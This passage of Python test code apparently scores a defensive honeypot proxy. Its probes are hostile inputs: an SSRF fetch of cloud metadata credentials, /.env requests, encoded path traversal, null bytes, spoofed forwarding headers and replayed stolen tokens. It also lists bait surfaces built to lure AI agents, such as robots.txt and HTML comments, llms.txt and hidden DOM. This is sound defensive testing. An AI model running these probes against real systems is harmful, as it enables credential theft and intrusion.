        method, path, body_b, extra_h = benign_normal_paths[i % len(benign_normal_paths)]
        ip = f"192.0.2.{10 + (i % 20)}"
        hdrs = {
            "X-Forwarded-For": ip,
            "User-Agent": f"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) Safari/605.1.{i % 9}",
        }
        hdrs.update(extra_h)
        hits_before = env.upstream.get_hits()
        st, _rh, rbody, ms = http_request(
            env.host, env.http_port, method, path, headers=hdrs, body=body_b, timeout=_FAST_TIMEOUT
        )
        hits_delta = env.upstream.get_hits() - hits_before
        rtext = _decode(rbody)
        benign_latencies.append(ms)
        if st == 200 and hits_delta == 1 and not _is_wordpress_maze(rtext):
            confusion.tn += 1
        else:
            confusion.fp += 1
            normal_fp += 1

    # Googlebot/2.1 obeys Disallow: in /robots.txt and crawls public routes
    googlebot_hdrs = {
        "X-Forwarded-For": "192.0.2.2",
        "User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    }
    googlebot_fp = 0
    hits_before = env.upstream.get_hits()
    gst, _gh, gbody, _gms = http_request(
        env.host, env.http_port, "GET", "/robots.txt", headers=googlebot_hdrs, timeout=_FAST_TIMEOUT
    )
    gtext = _decode(gbody)
    if gst == 200 and "Disallow:" in gtext and not _is_wordpress_maze(gtext):
        confusion.tn += 1
    else:
        confusion.fp += 1
        googlebot_fp += 1

    googlebot_public_paths = [
        "/",
        "/search?q=catalog",
        "/api/orders",
        "/api/orders/100",
        "/ok",
        "/login",
        "/search?q=pricing",
    ]
    for i in range(googlebot_crawl_count):
        path = googlebot_public_paths[i % len(googlebot_public_paths)]
        hits_before = env.upstream.get_hits()
        st, _rh, rbody, _ms = http_request(
            env.host, env.http_port, "GET", path, headers=googlebot_hdrs, timeout=_FAST_TIMEOUT
        )
        hits_delta = env.upstream.get_hits() - hits_before
        if st == 200 and hits_delta == 1 and not _is_wordpress_maze(_decode(rbody)):
            confusion.tn += 1
        else:
            confusion.fp += 1
            googlebot_fp += 1

    # Tricky benign inputs (zero false positives against exploit traps)
    tricky_benign_cases: list[tuple[str, str, bytes, dict[str, str]]] = [
        ("GET", "/search?q=O%27Brien", b"", {}),
        ("GET", "/search?q=SELECT+your+plan", b"", {}),
        ("GET", "/search?q=union+of+states", b"", {}),
        ("GET", "/search?q=eval+score+95", b"", {}),
        ("GET", "/api/orders/550e8400-e29b-41d4-a716-446655440000", b"", {}),
        (
            "GET",
            "/search?name=select+from+menu&reunion=1&selection=information_schema",
            b"",
            {},
        ),
        ("GET", "/search?tag=%3Cscript%3E", b"", {}),
        (
            "POST",
            "/api/orders",
            b'{"customer":"O\'Brien","note":"Please SELECT your plan for the union of states"}',
            {"Content-Type": "application/json"},
        ),
        (
            "POST",
            "/api/orders",
            b'{"uuid":"123e4567-e89b-12d3-a456-426614174000","eval_score":98.5}',
            {"Content-Type": "application/json"},
        ),
        (
            "POST",
            "/api/orders",
            b'{"memo":"DROP BY the office at 5pm to review the UNION report"}',
            {"Content-Type": "application/json"},
        ),
    ]
    tricky_fp = 0
    for rep in range(tricky_repeats):
        for idx, (method, path, body_b, extra_h) in enumerate(tricky_benign_cases):
            ip = f"192.0.2.{30 + idx}"
            hdrs = {
                "X-Forwarded-For": ip,
                "User-Agent": f"Mozilla/5.0 (TrickyBenign-{rep}-{idx})",
            }
            hdrs.update(extra_h)
            hits_before = env.upstream.get_hits()
            st, _rh, rbody, _ms = http_request(
                env.host,
                env.http_port,
                method,
                path,
                headers=hdrs,
                body=body_b,
                timeout=_FAST_TIMEOUT,
            )
            hits_delta = env.upstream.get_hits() - hits_before
            rtext = _decode(rbody)
            if (
                st == 200
                and hits_delta == 1
                and ("AKIA" not in rtext)
                and not _is_wordpress_maze(rtext)
            ):
                confusion.tn += 1
            else:
                confusion.fp += 1
                tricky_fp += 1

    # Shared-NAT legitimate peers alongside an active contained attacker on 192.0.2.90
    nat_ip = "192.0.2.90"
    nat_attacker_hdrs = {
        "X-Forwarded-For": nat_ip,
        "User-Agent": "SharedNatAttacker/1.0",
        "Accept": "*/*",
    }
    nat_trip_st, _nh, _nb, _nms = http_request(
        env.host, env.http_port, "GET", "/.env", headers=nat_attacker_hdrs, timeout=_FAST_TIMEOUT
    )
    shared_nat_fp = 0
    for i in range(shared_nat_count):
        peer_hdrs = {
            "X-Forwarded-For": nat_ip,
            "User-Agent": f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/131.0 NatUser/{i}",
            "Accept": "application/json" if i % 2 == 0 else "text/html",
        }
        path = "/api/orders" if i % 2 == 0 else "/"
        hits_before = env.upstream.get_hits()
        st, _rh, rbody, _ms = http_request(
            env.host, env.http_port, "GET", path, headers=peer_hdrs, timeout=_FAST_TIMEOUT
        )
        hits_delta = env.upstream.get_hits() - hits_before
        if st == 200 and hits_delta == 1 and not _is_wordpress_maze(_decode(rbody)):
            confusion.tn += 1
        else:
            confusion.fp += 1
            shared_nat_fp += 1

    p1_checks.append(
        CheckResult(
            id="P1.benign_corpus",
            pillar="classification",
            name="Benign & tricky-input zero false positives",
            passed=(normal_fp == 0 and tricky_fp == 0),
            detail=(
                f"normal_fp={normal_fp}/{normal_count}, "
                f"tricky_fp={tricky_fp}/{len(tricky_benign_cases) * tricky_repeats}"
            ),
            latency_ms=sum(benign_latencies) / max(1, len(benign_latencies)),
            category="benign",
        )
    )
    p1_checks.append(
        CheckResult(
            id="P1.googlebot_shared_nat",
            pillar="classification",
            name="Googlebot & shared-NAT peer protection",
            passed=(nat_trip_st == 403 and googlebot_fp == 0 and shared_nat_fp == 0),
            detail=(
                f"nat_attacker_trip={nat_trip_st}, "
                f"googlebot_fp={googlebot_fp}/{googlebot_crawl_count + 1}, "
                f"shared_nat_fp={shared_nat_fp}/{shared_nat_count}"
            ),
            category="benign_safety",
        )
    )

    # 1d. Honest out-of-scope app-logic probes (4 probes, excluded from in-scope MCC)
    oos_probes = [
        ("GET", "/api/orders/999", b"", {}),
        ("GET", "/search?q=widget&sort=price", b"", {}),
        (
            "POST",
            "/login",
            b'{"username":"admin","password":"password123"}',
            {"Content-Type": "application/json"},
        ),
        ("GET", "/admin/dashboard", b"", {}),
    ]
    for idx, (method, path, body_b, extra_h) in enumerate(oos_probes):
        hdrs = {"X-Forwarded-For": f"198.51.100.{71 + idx}", "User-Agent": "OutOfScopeProbe/1.0"}
        hdrs.update(extra_h)
        hits_before = env.upstream.get_hits()
        st, _rh, rbody, _ms = http_request(
            env.host, env.http_port, method, path, headers=hdrs, body=body_b, timeout=_FAST_TIMEOUT
        )
        hits_delta = env.upstream.get_hits() - hits_before
        confusion.out_of_scope_total += 1
        if st == 403 or hits_delta == 0 or _is_wordpress_maze(_decode(rbody)):
            confusion.out_of_scope_caught += 1

    p1_checks.append(
        CheckResult(
            id="P1.out_of_scope_disclosure",
            pillar="classification",
            name="Honest out-of-scope app-logic disclosure",
            passed=True,
            detail=(
                f"{confusion.out_of_scope_caught}/{confusion.out_of_scope_total} "
                f"app-logic probes caught (excluded from in-scope MCC)"
            ),
            category="methodology",
        )
    )

    # Disqualifier: BENIGN_FPR_EXCEEDED
    if confusion.fpr() > 0.005 or googlebot_fp > 0 or shared_nat_fp > 0:
        disqualifiers.append(
            Disqualifier(
                code="BENIGN_FPR_EXCEEDED",
                reason="Benign false-positive rate exceeded 0.5% or Googlebot/shared-NAT peer was falsely blocked",
                evidence=(
                    f"fpr={confusion.fpr():.4f} (fp={confusion.fp}/{confusion.fp + confusion.tn}), "
                    f"googlebot_fp={googlebot_fp}, shared_nat_fp={shared_nat_fp}"
                ),
            )
        )

    p1_score = round(25.0 * max(0.0, confusion.mcc()), 2)
    pillar_1 = PillarScore(
        key="classification",
        name="Classification Quality",
        score=p1_score,
        max_points=25.0,
        metrics={
            "mcc": round(confusion.mcc(), 4),
            "tpr": round(confusion.tpr(), 4),
            "fpr": round(confusion.fpr(), 4),
            "exploit_families": f"{len(exploit_families_caught)}/6",
        },
        checks=p1_checks,
    )

    # ==================================================================
    # PILLAR 2: Anti-AI Entrapment & Deception Fidelity (max 20.0 pts)
    # ==================================================================
    p2_checks: list[CheckResult] = []
    upstream_leaks_maze = 0

    # 2a. Filter-Resilient Capture (8.0 pts = 1.6 pts x 5 distinct AI personas)
    def _run_http_persona(
        persona_id: str, ip: str, ua: str, trap_path: str, followup_path: str
    ) -> tuple[str, bool, str, float, list[tuple[str, str]]]:
        if not trap_path:
            return persona_id, False, "discovery bait path not emitted", 0.0, []
        hdrs = {"X-Forwarded-For": ip, "User-Agent": ua}
        st1, _h1, b1, ms1 = http_request(
            env.host, env.http_port, "GET", trap_path, headers=hdrs, timeout=_TARPIT_TIMEOUT
        )
        t1 = _decode(b1)
        st2, _h2, b2, ms2 = http_request(
            env.host, env.http_port, "GET", followup_path, headers=hdrs, timeout=_TARPIT_TIMEOUT
        )
        t2 = _decode(b2)
        ok = (
            st1 == 200
            and _is_wordpress_maze(t1)
            and st2 == 200
            and _is_wordpress_maze(t2)
        )
        samples = [(f"{persona_id}_entry", t1), (f"{persona_id}_followup", t2)]
        detail = f"entry={st1} ({len(t1)}B), followup={st2} ({len(t2)}B), maze={ok}"
        return persona_id, ok, detail, (ms1 + ms2) / 2.0, samples

    hits_before_personas = env.upstream.get_hits()
    llms_or_dom_ok_surfaces = bool(
        bait.get("llms_path") and bait.get("schema_ref_header") and bait.get("aria_path")
    )
    llms_dom_path = bait.get("llms_path") or bait.get("aria_path") or bait.get("schema_ref_header", "")

    persona_specs = [
        ("persona_a_robots", "198.51.100.101", "RobotsIgnoreCommentAI/1.0", bait.get("robots_path", ""), "/"),
        ("persona_b_agent_card", "198.51.100.102", "AgentCardDiscoveryAI/1.0", bait.get("agent_card_path", ""), "/api/orders"),
        ("persona_c_llms_dom", "198.51.100.103", "LlmsDomHeaderAI/1.0", llms_dom_path, "/"),
        ("persona_d_html_comment", "198.51.100.104", "ClassicCommentAI/1.0", bait.get("html_comment_path", ""), "/"),
    ]
    persona_results: dict[str, tuple[bool, str, float]] = {}
    with ThreadPoolExecutor(max_workers=5) as pool:
        futs = {
            pool.submit(_run_http_persona, pid, ip, ua, tp, fp): pid
            for pid, ip, ua, tp, fp in persona_specs
        }
        vlm_fut = pool.submit(_probe_vlm_svg_persona, env)
        for fut in as_completed(futs):
            pid, ok, detail, avg_ms, samples = fut.result()
            if pid == "persona_c_llms_dom":
                ok = ok and llms_or_dom_ok_surfaces
                detail = (
                    f"llms={bool(bait.get('llms_path'))} "
                    f"schema_ref={bool(bait.get('schema_ref_header'))} "
                    f"aria_dom={bool(bait.get('aria_path'))} | {detail}"
                )
            persona_results[pid] = (ok, detail, avg_ms)
            passive_payloads.extend(samples)
            if avg_ms > 0:
                tarpit_latencies_ms.append(avg_ms)
        vlm_ok, vlm_detail, vlm_ms, vlm_samples = vlm_fut.result()
        passive_payloads.extend(vlm_samples)
        persona_results["persona_e_vlm_svg"] = (vlm_ok, vlm_detail, vlm_ms)

    upstream_leaks_maze += env.upstream.get_hits() - hits_before_personas

    persona_labels = [
        ("persona_a_robots", "P2.persona_robots", "Persona A: comment-ignoring robots.txt agent"),
        ("persona_b_agent_card", "P2.persona_agent_card", "Persona B: /.well-known/agent.json agent"),
        ("persona_c_llms_dom", "P2.persona_llms_dom", "Persona C: /llms.txt + Link header + aria-hidden DOM"),
        ("persona_d_html_comment", "P2.persona_html_comment", "Persona D: classic HTML-comment agent"),
        ("persona_e_vlm_svg", "P2.persona_vlm_svg", "Persona E: agent that judges a picture (VLM SVG)"),
    ]
    personas_caught = 0
    for key, cid, title in persona_labels:
        ok, detail, ms = persona_results.get(key, (False, "not executed", 0.0))
        if ok:
            personas_caught += 1
        p2_checks.append(
            CheckResult(
                id=cid,
                pillar="ai_entrapment",
                name=title,
                passed=ok,
                detail=detail,
                latency_ms=ms,
                category="persona_capture",
            )
        )
    persona_pts = 8.0 * (personas_caught / 5.0)

    # 2b. Traversal Depth (15 quick / 30 full), Frontier Expansion & Deterministic Coherence (6.0 pts)
    target_hops = 15 if quick else 30
    crawler_hdrs = {
        "X-Forwarded-For": "198.51.100.106",
        "User-Agent": "DeepFrontierCrawler/1.0",
        "Accept": "text/html",
    }
    seed_path = bait.get("robots_path") or bait.get("agent_card_path") or ""
    hits_before_crawl = env.upstream.get_hits()
    visited_bodies: dict[str, bytes] = {}
    frontier: list[str] = [seed_path] if seed_path else []
    queued: set[str] = set(frontier)
    discovered_unique_links: set[str] = set()
    dead_ends = 0
    crawl_latencies: list[float] = []

    def _fetch_hop(hop_path: str) -> tuple[str, int, str, bytes, float]:
        st, rh, rbody, ms = http_request(
            env.host, env.http_port, "GET", hop_path, headers=crawler_hdrs, timeout=_TARPIT_TIMEOUT
        )
        return hop_path, st, rh.get("content-type", ""), rbody, ms

    # Crawl wave 0 sequentially to ensure session enters BanTable::Tarpit before fanning out.
    if frontier:
        first_path = frontier.pop(0)
        hp, st, ct, rbody, ms = _fetch_hop(first_path)
        crawl_latencies.append(ms)
        tarpit_latencies_ms.append(ms)
        if st == 200 and rbody:
            visited_bodies[hp] = rbody
            txt = _decode(rbody)
            passive_payloads.append(("maze_hop_0", txt))
            links = _extract_links_from_maze(txt, ct)
            if not links:
                dead_ends += 1
            for lnk in links:
                discovered_unique_links.add(lnk)
                if lnk not in queued:
                    queued.add(lnk)
                    frontier.append(lnk)

    # Parallel BFS waves (bounded to 8 concurrent workers, well below tarpit_permits=48)
    with ThreadPoolExecutor(max_workers=8) as pool:
        while frontier and len(visited_bodies) < target_hops:
            need = target_hops - len(visited_bodies)
            batch = frontier[: min(need, 8)]
            del frontier[: len(batch)]
            futs = [pool.submit(_fetch_hop, p) for p in batch]
            for fut in as_completed(futs):
                hp, st, ct, rbody, ms = fut.result()
                crawl_latencies.append(ms)
                tarpit_latencies_ms.append(ms)
                if st == 200 and rbody:
                    visited_bodies[hp] = rbody
                    txt = _decode(rbody)
                    if len(visited_bodies) <= 6:
                        passive_payloads.append((f"maze_hop_{len(visited_bodies)}", txt))
                    links = _extract_links_from_maze(txt, ct)
                    if not links:
                        dead_ends += 1
                    for lnk in links:
                        discovered_unique_links.add(lnk)
                        if lnk not in queued:
                            queued.add(lnk)
                            frontier.append(lnk)

    # Deterministic coherence check: re-request 2 visited maze paths and verify byte-identical output
    recheck_paths = [p for p in visited_bodies.keys() if p != seed_path][:2]
    if not recheck_paths and visited_bodies:
        recheck_paths = list(visited_bodies.keys())[:1]
    coherence_matches = 0
    with ThreadPoolExecutor(max_workers=2) as pool:
        futs = [pool.submit(_fetch_hop, p) for p in recheck_paths]
        for fut in as_completed(futs):
            hp, st, _ct, rbody, ms = fut.result()
            tarpit_latencies_ms.append(ms)
            if st == 200 and rbody == visited_bodies.get(hp):
                coherence_matches += 1

    upstream_leaks_maze += env.upstream.get_hits() - hits_before_crawl

    depth_ok = len(visited_bodies) >= target_hops
    frontier_ok = len(discovered_unique_links) >= target_hops and dead_ends == 0
    coherence_ok = len(recheck_paths) > 0 and coherence_matches == len(recheck_paths)

    depth_pts = (
        (2.0 if depth_ok else 2.0 * min(1.0, len(visited_bodies) / max(1, target_hops)))
        + (2.0 if frontier_ok else 0.0)
        + (2.0 if coherence_ok else 0.0)
    )
    p2_checks.append(
        CheckResult(
            id="P2.maze_depth_frontier",
            pillar="ai_entrapment",
            name=f"Maze traversal depth ({target_hops} hops) & expanding frontier",
            passed=(depth_ok and frontier_ok),
            detail=(
                f"hops={len(visited_bodies)}/{target_hops}, "
                f"unique_links={len(discovered_unique_links)}, dead_ends={dead_ends}"
            ),
            latency_ms=sum(crawl_latencies) / max(1, len(crawl_latencies)),
            category="maze_depth",
        )
    )
    p2_checks.append(
        CheckResult(
            id="P2.deterministic_coherence",
            pillar="ai_entrapment",
            name="Byte-identical deterministic maze coherence",
            passed=coherence_ok,
            detail=f"{coherence_matches}/{len(recheck_paths)} re-requested (session, path) nodes byte-identical",
            category="coherence",
        )
    )

    # 2c. Vertical Fidelity (6.0 pts): a WordPress in HTML & JSON modes
    vf_ip = "198.51.100.107"
    hits_before_vf = env.upstream.get_hits()
    # Trap IP via signed WAF tarpit so HTML and JSON requests both inspect the same WordPress vertical
    _send_waf_alert(
        env,
        {
            "source": "coraza",
            "rule_id": "990001",
            "category": "ai_probe",
            "client_ip": vf_ip,
            "action": "tarpit",
        },
    )
    with ThreadPoolExecutor(max_workers=2) as pool:
        f_html = pool.submit(
            http_request,
            env.host,
            env.http_port,
            "GET",
            "/wp-admin/edit.php",
            {"X-Forwarded-For": vf_ip, "User-Agent": "VerticalCheck/1.0", "Accept": "text/html"},
            b"",
            _TARPIT_TIMEOUT,
        )
        f_json = pool.submit(
            http_request,
            env.host,
            env.http_port,
            "GET",
            "/wp-json/wp/v2/posts",
            {
                "X-Forwarded-For": vf_ip,
                "User-Agent": "VerticalCheck/1.0",
                "Accept": "application/json",
            },
            b"",
            _TARPIT_TIMEOUT,
        )
        hst, _hh, hbody, hms = f_html.result()
        jst, _jh, jbody, jms = f_json.result()
    upstream_leaks_maze += env.upstream.get_hits() - hits_before_vf

    htext = _decode(hbody)
    jtext = _decode(jbody)
    passive_payloads.append(("vertical_wp_html", htext))
    passive_payloads.append(("vertical_wp_json", jtext))
    tarpit_latencies_ms.extend([hms, jms])

    html_fidelity_ok = (
        hst == 200
        and _is_wordpress_maze(htext)
        and "wp-admin" in htext
        and "<table" in htext
    )
    json_fidelity_ok = False
    if jst == 200:
        try:
            jobj = json.loads(jtext)
            # `/wp/v2/posts` answers a list of posts, as the real one does.
            json_fidelity_ok = (
                isinstance(jobj, list)
                and len(jobj) >= 2
                and all({"id", "date", "slug", "link", "title", "_links"} <= post.keys() for post in jobj)
            )
        except json.JSONDecodeError:
            json_fidelity_ok = False

    vertical_pts = (3.0 if html_fidelity_ok else 0.0) + (3.0 if json_fidelity_ok else 0.0)
    p2_checks.append(
        CheckResult(
            id="P2.vertical_fidelity",
            pillar="ai_entrapment",
            name="WordPress vertical fidelity (HTML & JSON)",
            passed=(html_fidelity_ok and json_fidelity_ok),
            detail=f"html_wp={html_fidelity_ok} ({len(htext)}B), json_wp={json_fidelity_ok} ({len(jtext)}B)",
            latency_ms=(hms + jms) / 2.0,
            category="vertical_fidelity",
        )
    )

    p2_score = round(min(20.0, persona_pts + depth_pts + vertical_pts), 2)
    pillar_2 = PillarScore(
        key="ai_entrapment",
        name="Anti-AI Entrapment",
        score=p2_score,
        max_points=20.0,
        metrics={
            "personas_caught": f"{personas_caught}/5",
            "maze_hops": len(visited_bodies),
            "unique_links": len(discovered_unique_links),
            "coherence": f"{coherence_matches}/{len(recheck_paths)}",
        },
        checks=p2_checks,
    )

    # ==================================================================
    # PILLAR 3: Cost Asymmetry & Zero-Leak Protection (max 15.0 pts)
    # ==================================================================
    p3_checks: list[CheckResult] = []

    # 3a. Upstream Isolation (6.0 pts)
    total_upstream_leaks = upstream_leaks_exploits + upstream_leaks_maze + waf_ai_upstream_leaks
    iso_ok = total_upstream_leaks == 0
    iso_pts = 6.0 if iso_ok else 0.0
    p3_checks.append(
        CheckResult(
            id="P3.upstream_isolation",
            pillar="cost_asymmetry",
            name="Zero upstream hits during maze crawls & exploit decoys",
            passed=iso_ok,
            detail=(
                f"total_leaks={total_upstream_leaks} "
                f"(exploits={upstream_leaks_exploits}, maze={upstream_leaks_maze}, waf_ai={waf_ai_upstream_leaks})"
            ),
            category="isolation",
        )
    )

    # 3b. Defender Zero-LLM Asymmetry (5.0 pts)
    metrics_now = env.read_metrics()
    llm_calls = _metric_sum(metrics_now, "haldir_llm_requests_total")
    avg_tarpit_ms = sum(tarpit_latencies_ms) / max(1, len(tarpit_latencies_ms))
    avg_benign_ms = sum(benign_latencies) / max(1, len(benign_latencies))
    dwell_ratio = avg_tarpit_ms / max(0.1, avg_benign_ms)
    zero_llm_ok = llm_calls == 0.0
    dwell_ok = avg_tarpit_ms >= 200.0 and dwell_ratio >= 3.0
    asym_pts = (3.0 if zero_llm_ok else 0.0) + (2.0 if dwell_ok else 0.0)
    p3_checks.append(
        CheckResult(
            id="P3.zero_llm_asymmetry",
            pillar="cost_asymmetry",
            name="Zero defender LLM calls & slow-drip dwell asymmetry",
            passed=(zero_llm_ok and dwell_ok),
            detail=(
                f"llm_calls={int(llm_calls)}, avg_tarpit={avg_tarpit_ms:.1f}ms, "
                f"avg_benign={avg_benign_ms:.2f}ms ({dwell_ratio:.1f}x amplification)"
            ),
            latency_ms=avg_tarpit_ms,
            category="cost_asymmetry",
        )
    )

    # 3c. Cross-IP Stolen Credential Revocation (4.0 pts)
    imds_secrets_to_guard: list[str] = []
    hits_before_imds = env.upstream.get_hits()
    imds_text, role = "", ""
    # As on a real machine: first the name of the role, then its keys.
    for _ in range(2):
        ist, _ih, ibody, ims = http_request(
            env.host,
            env.http_port,
            "GET",
            f"/search?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/{role}",
            headers={"X-Forwarded-For": "198.51.100.120", "User-Agent": "CloudCredThief/1.0"},
            timeout=_TARPIT_TIMEOUT,
        )
        imds_text = _decode(ibody)
        role = imds_text.strip() if re.fullmatch(r"[\w-]{3,64}\s*", imds_text) else role
    passive_payloads.append(("pillar3_imds_decoy", imds_text))
    imds_akia = ""
    imds_secret = ""
    imds_bearer = ""
    if ist == 200:
        try:
            imds_obj = json.loads(imds_text)
            imds_akia = str(imds_obj.get("AccessKeyId", ""))
            imds_secret = str(imds_obj.get("SecretAccessKey", ""))
            imds_bearer = str(imds_obj.get("Token", ""))
        except json.JSONDecodeError:
            pass

    for sec in (imds_akia, imds_secret, imds_bearer):
        if len(sec) >= 8:
            imds_secrets_to_guard.append(sec)

    imds_minted_ok = (
        ist == 200
        and bool(_AKIA_RE.fullmatch(imds_akia))
        and bool(imds_secret)
        and len(imds_bearer) >= 24
        and (env.upstream.get_hits() - hits_before_imds) == 0
    )

    # Replay 1: Stateless BearerToken from fresh IP 203.0.113.201 -> caught & revoked (403)
    bearer_replay_1_ok = False
    bearer_replay_2_ok = False
    if imds_bearer:
        hb = env.upstream.get_hits()
        st_b1, _, _, _ = http_request(
            env.host,
            env.http_port,
            "GET",
            "/api/orders",
            headers={
                "X-Forwarded-For": "203.0.113.201",
                "User-Agent": "StolenBearerReplay1/1.0",
                "Authorization": f"Bearer {imds_bearer}",
            },
            timeout=_FAST_TIMEOUT,
        )
        bearer_replay_1_ok = st_b1 == 403 and (env.upstream.get_hits() - hb) == 0

        # Second fresh IP 203.0.113.202 -> hits BanTable.revoked_credentials fast path (403)
        hb2 = env.upstream.get_hits()
        st_b2, _, _, _ = http_request(
            env.host,
            env.http_port,
            "GET",
            "/api/orders",
            headers={
                "X-Forwarded-For": "203.0.113.202",
                "User-Agent": "StolenBearerReplay2/1.0",
                "Authorization": f"Bearer {imds_bearer}",
            },
            timeout=_FAST_TIMEOUT,
        )
        bearer_replay_2_ok = st_b2 == 403 and (env.upstream.get_hits() - hb2) == 0

    # Replay 2: AKIA SigV4 cross-IP revocation
    # Try direct SigV4 replay of IMDS AKIA; if not statically registered (inline decoy),
    # ingest via authenticated CloudTrail canary-trip webhook and prove cross-IP SigV4 block,
    # PLUS verify direct static AKIA canary from SQLite (seeded by wordpress profile).
    akia_replay_ok = False
    if imds_akia:
        sigv4 = (
            f"AWS4-HMAC-SHA256 Credential={imds_akia}/20261220/us-east-1/s3/aws4_request, "
            "SignedHeaders=host, Signature=00"
        )
        hb = env.upstream.get_hits()
        st_a1, _, _, _ = http_request(
            env.host,
            env.http_port,
            "GET",
            "/api/orders",
            headers={
                "X-Forwarded-For": "203.0.113.204",
                "User-Agent": "StolenAkiaDirect/1.0",
                "Authorization": sigv4,
            },
            timeout=_FAST_TIMEOUT,
        )
        if st_a1 == 403 and (env.upstream.get_hits() - hb) == 0:
            akia_replay_ok = True
        else:
            # Out-of-band CloudTrail trip revokes IMDS AKIA across all IPs immediately
            ing_st, _, _, _ = _send_canary_trip_ingest(
                env,
                {
                    "kind": "aws_access_key",
                    "token": imds_akia,
                    "source": "aws_cloudtrail",
                },
            )
            hb2 = env.upstream.get_hits()
            st_a2, _, _, _ = http_request(
                env.host,
                env.http_port,
                "GET",
                "/api/orders",
                headers={
                    "X-Forwarded-For": "203.0.113.202",
                    "User-Agent": "StolenAkiaAfterIngest/1.0",
                    "Authorization": sigv4,
                },
                timeout=_FAST_TIMEOUT,
            )
            akia_replay_ok = (
                ing_st == 202 and st_a2 == 403 and (env.upstream.get_hits() - hb2) == 0
            )

    db_secrets, static_akia = _load_db_secrets(env.sqlite_path)
    static_akia_ok = True
    if static_akia:
        sigv4_static = (
            f"AWS4-HMAC-SHA256 Credential={static_akia}/20261220/us-east-1/s3/aws4_request, "
            "SignedHeaders=host, Signature=00"
        )
        hbs = env.upstream.get_hits()
        st_s1, _, _, _ = http_request(
            env.host,
            env.http_port,
            "GET",
            "/api/orders",
            headers={
                "X-Forwarded-For": "203.0.113.205",
                "User-Agent": "StaticAkiaReplay1/1.0",
                "Authorization": sigv4_static,
            },
            timeout=_FAST_TIMEOUT,
        )
        st_s2, _, _, _ = http_request(
            env.host,
            env.http_port,
            "GET",
            "/api/orders",
            headers={
                "X-Forwarded-For": "203.0.113.206",
                "User-Agent": "StaticAkiaReplay2/1.0",
                "Authorization": sigv4_static,
            },
            timeout=_FAST_TIMEOUT,
        )
        static_akia_ok = (
            st_s1 == 403 and st_s2 == 403 and (env.upstream.get_hits() - hbs) == 0
        )

    # Negative check: 1-bit/1-char corrupted token MUST NOT falsely match (200 OK upstream)
    corrupted_ok = False
    if imds_bearer:
        bad_bearer = _corrupt_token_char(imds_bearer)
        hbc = env.upstream.get_hits()
        st_c, _, _, _ = http_request(
            env.host,
            env.http_port,
            "GET",
            "/ok",
            headers={
                "X-Forwarded-For": "203.0.113.203",
                "User-Agent": "CorruptedTokenCheck/1.0",
                "Authorization": f"Bearer {bad_bearer}",
            },
            timeout=_FAST_TIMEOUT,
        )
        corrupted_ok = st_c == 200 and (env.upstream.get_hits() - hbc) == 1

    cred_all_ok = (
        imds_minted_ok
        and bearer_replay_1_ok
        and bearer_replay_2_ok
        and akia_replay_ok
        and static_akia_ok
        and corrupted_ok
    )
    cred_pts = (
        (1.0 if imds_minted_ok else 0.0)
        + (1.0 if (bearer_replay_1_ok and bearer_replay_2_ok) else 0.0)
        + (1.0 if (akia_replay_ok and static_akia_ok) else 0.0)
        + (1.0 if corrupted_ok else 0.0)
    )
    p3_checks.append(
        CheckResult(
            id="P3.cred_revocation",
            pillar="cost_asymmetry",
            name="Cross-IP stolen credential revocation & corrupted-token safety",
            passed=cred_all_ok,
            detail=(
                f"imds_minted={imds_minted_ok}, bearer_cross_ip={bearer_replay_1_ok and bearer_replay_2_ok}, "
                f"akia_revoked={akia_replay_ok}, static_akia={static_akia_ok}, "
                f"corrupted_no_fp={corrupted_ok}"
            ),
            latency_ms=ims,
            category="credential_revocation",
        )
    )

    p3_score = round(min(15.0, iso_pts + asym_pts + cred_pts), 2)
    pillar_3 = PillarScore(
        key="cost_asymmetry",
        name="Cost Asymmetry & Zero-Leak",
        score=p3_score,
        max_points=15.0,
        metrics={
            "upstream_leaks": total_upstream_leaks,
            "defender_llm_calls": int(llm_calls),
            "dwell_amplification_x": round(dwell_ratio, 1),
            "cred_revocation_ok": cred_all_ok,
        },
        checks=p3_checks,
    )

    # ==================================================================
    # PILLAR 4: Security Boundary & Evasion Resilience (max 15.0 pts)
    # ==================================================================
    p4_checks: list[CheckResult] = []

    # 4a. Encoding & Null-Byte Checks (4.0 pts)
    enc_cases = [
        ("double_traversal", "/%252e%252e/.env", 403, "198.51.100.130"),
        ("quad_traversal", "/%2525252e%2525252e/.env", 403, "198.51.100.131"),
        ("single_null", "/%00/", 400, "198.51.100.132"),
        ("double_null", "/%2500/", 400, "198.51.100.133"),
    ]
    enc_passed = 0
    for name, path, expected_status, ip in enc_cases:
        hb = env.upstream.get_hits()
        st, _, _, _ = http_request(
            env.host,
            env.http_port,
            "GET",
            path,
            headers={"X-Forwarded-For": ip, "User-Agent": f"EvasionCheck-{name}/1.0"},
            timeout=_FAST_TIMEOUT,
        )
        if st == expected_status and (env.upstream.get_hits() - hb) == 0:
            enc_passed += 1
    enc_pts = 4.0 * (enc_passed / len(enc_cases))
    p4_checks.append(
        CheckResult(
            id="P4.encoding_null_evasion",
            pillar="security_boundary",
            name="Multi-encoded traversal & null-byte evasion blocking",
            passed=(enc_passed == len(enc_cases)),
            detail=f"{enc_passed}/{len(enc_cases)} canonicalization & null-byte guards enforced",
            category="canonicalization",
        )
    )

    # 4b. Spoofing & Plane Isolation (5.0 pts)
    spoof_subchecks: list[tuple[str, bool]] = []

    # (i) Right-to-left multi-hop XFF: left allowlist IP spoofed, rightmost untrusted is 203.0.113.99
    hb = env.upstream.get_hits()
    st_xff, _, _, _ = http_request(
        env.host,
        env.http_port,
        "GET",
        "/.env",
        headers={
            "X-Forwarded-For": "10.99.0.5, 203.0.113.99",
            "User-Agent": "XffSpoofProbe/1.0",
        },
        timeout=_FAST_TIMEOUT,
    )
    xff_ok = st_xff == 403 and (env.upstream.get_hits() - hb) == 0
    spoof_subchecks.append(("xff_rtl", xff_ok))

    # (ii) Forged HMAC on admin ingest -> 401 Unauthorized
    st_hmac, _, _, _ = _send_waf_alert(
        env,
        {
            "source": "coraza",
            "rule_id": "942100",
            "category": "sqli",
            "client_ip": "198.51.100.134",
        },
        signature="sha256=deadbeef",
    )
    forged_hmac_ok = st_hmac == 401
    spoof_subchecks.append(("forged_hmac_401", forged_hmac_ok))

    # (iii) Data-plane :check_port returns 404 on /metrics and /_haldir/ingest/waf-alert
    st_chk_m, _, _, _ = http_request(
        env.host, env.check_port, "GET", "/metrics", timeout=_FAST_TIMEOUT
    )
